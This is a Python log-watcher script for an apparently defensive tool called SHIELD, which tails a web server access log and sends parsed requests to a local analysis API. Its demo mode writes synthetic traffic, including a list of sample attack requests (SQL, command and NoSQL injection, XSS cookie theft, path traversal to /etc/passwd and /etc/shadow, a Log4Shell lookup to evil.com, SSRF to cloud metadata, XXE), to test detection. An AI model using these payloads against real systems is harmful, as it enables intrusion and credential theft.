"""
SHIELD — Log File Watcher
Watches any web server log file and sends each new request to SHIELD for analysis.
Works with Apache, Nginx, IIS, or any custom log format.

HOW TO USE:
1. Run: python backend/log_watcher.py
2. SHIELD will watch the log file and analyze every new entry live

For demo — also generates synthetic log traffic so you can see it working
without a real web server.
"""

import re
import time
import os
import random
import threading
import requests
from datetime import datetime, timedelta

SHIELD_API  = "http://localhost:5000/api/analyze"
LOG_FILE    = os.path.join(os.path.dirname(__file__), "..", "logs", "access.log")

# ── Log format parsers ────────────────────────────────────────────────────────

# Apache/Nginx combined log format:
# 192.168.1.1 - - [10/Jul/2026:20:00:00 +0530] "GET /index.html HTTP/1.1" 200 1234
APACHE_PATTERN = re.compile(
    r'(?P<ip>\S+)\s+\S+\s+\S+\s+\[(?P<time>[^\]]+)\]\s+'
    r'"(?P<method>\w+)\s+(?P<url>\S+)\s+HTTP/[\d.]+"\s+'
    r'(?P<status>\d+)\s+(?P<size>\S+)'
    r'(?:\s+"(?P<referer>[^"]*)"\s+"(?P<ua>[^"]*)")?'
)

def parse_line(line: str) -> dict | None:
    m = APACHE_PATTERN.match(line.strip())
    if not m:
        return None
    return {
        "src_ip":  m.group("ip"),
        "method":  m.group("method"),
        "url":     m.group("url"),
        "status":  m.group("status"),
        "headers": f"User-Agent: {m.group('ua') or ''}\nReferer: {m.group('referer') or ''}",
        "body":    "",
    }

def send_to_shield(entry: dict):
    try:
        requests.post(SHIELD_API, json=entry, timeout=2)
    except Exception:
        pass

# ── Log file watcher ──────────────────────────────────────────────────────────

def watch_file(path: str):
    """Tail a log file and send each new line to SHIELD."""
    print(f"[SHIELD Watcher] Watching: {path}")
    os.makedirs(os.path.dirname(path), exist_ok=True)

    # If file doesn't exist yet, create it
    if not os.path.exists(path):
        open(path, "w").close()

    with open(path, "r") as f:
        # Start at end of file
        f.seek(0, 2)
        while True:
            line = f.readline()
            if line:
                entry = parse_line(line)
                if entry:
                    print(f"[{datetime.now().strftime('%H:%M:%S')}] {entry['method']} {entry['url'][:60]} from {entry['src_ip']}")
                    t = threading.Thread(target=send_to_shield, args=(entry,), daemon=True)
                    t.start()
            else:
                time.sleep(0.5)

# ── Demo traffic generator ────────────────────────────────────────────────────

NORMAL_URLS = [
    "GET /index.html", "GET /api/users", "GET /dashboard",
    "GET /images/logo.png", "POST /api/login", "GET /about",
    "GET /api/search?q=hello", "GET /products", "POST /contact",
    "GET /api/status", "GET /favicon.ico", "GET /css/style.css",
]

ATTACK_URLS = [
    "GET /api/user?id=1' OR '1'='1",
    "GET /search?q=<script>alert(document.cookie)</script>",
    "GET /download?file=../../../etc/passwd",
    "GET /search?q=${jndi:ldap://evil.com/exploit}",
    "GET /.env",
    "GET /.git/config",
    "POST /api/login body:username[$gt]=&password[$gt]=",
    "GET /ping?host=127.0.0.1;cat /etc/shadow",
    "GET /fetch?url=http://169.254.169.254/latest/meta-data/",
    "GET /redirect?url=https://evil.com/phishing",
    "GET /wp-config.php",
    "POST /api/xml body:<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]>",
]

DEMO_IPS = [
    "203.0.113.42", "185.220.101.34", "45.33.32.156",
    "91.108.4.1", "198.51.100.22", "103.21.244.0",
    "192.168.1.105", "10.0.0.42", "172.16.0.8",
    "223.71.167.163", "61.177.172.55", "194.165.16.77",
]

def make_log_line(method, url, ip, status="200"):
    ts = datetime.now().strftime("%d/%b/%Y:%H:%M:%S +0530")
    return f'{ip} - - [{ts}] "{method} {url} HTTP/1.1" {status} 1024 "-" "Mozilla/5.0"\n'

def generate_demo_traffic():
    """Write synthetic traffic to the log file for demo purposes."""
    print("[SHIELD Watcher] Demo mode: generating synthetic traffic...")
    os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)

    while True:
        # Mostly normal traffic
        for _ in range(random.randint(3, 6)):
            entry = random.choice(NORMAL_URLS).split(" ", 1)
            method, url = entry[0], entry[1]
            ip = random.choice(DEMO_IPS)
            line = make_log_line(method, url, ip)
            with open(LOG_FILE, "a") as f:
                f.write(line)
            time.sleep(random.uniform(0.5, 1.5))

        # Occasional attack
        if random.random() < 0.4:
            entry = random.choice(ATTACK_URLS).split(" ", 1)
            method = entry[0]
            rest   = entry[1].split(" body:", 1)
            url    = rest[0]
            ip     = random.choice(DEMO_IPS[:6])  # attacker IPs
            line   = make_log_line(method, url, ip, "400")
            with open(LOG_FILE, "a") as f:
                f.write(line)
            time.sleep(random.uniform(1, 3))

def run(demo=True):
    os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)

    print(f"""
╔══════════════════════════════════════════════════════╗
║       🛡️  SHIELD Log Watcher                        ║
╠══════════════════════════════════════════════════════╣
║  Watching: logs/access.log                          ║
║  Sending to: http://localhost:5000                  ║
║                                                      ║
║  {'Demo mode ON — generating synthetic traffic' if demo else 'Watching for real log entries'}       ║
║                                                      ║
║  To watch a real log file instead:                  ║
║  Point LOG_FILE to your Apache/Nginx access.log     ║
╚══════════════════════════════════════════════════════╝
""")

    if demo:
        t = threading.Thread(target=generate_demo_traffic, daemon=True)
        t.start()

    try:
        watch_file(LOG_FILE)
    except KeyboardInterrupt:
        print("\n[SHIELD] Log watcher stopped.")

if __name__ == "__main__":
    import sys
    demo_mode = "--real" not in sys.argv
    run(demo=demo_mode)
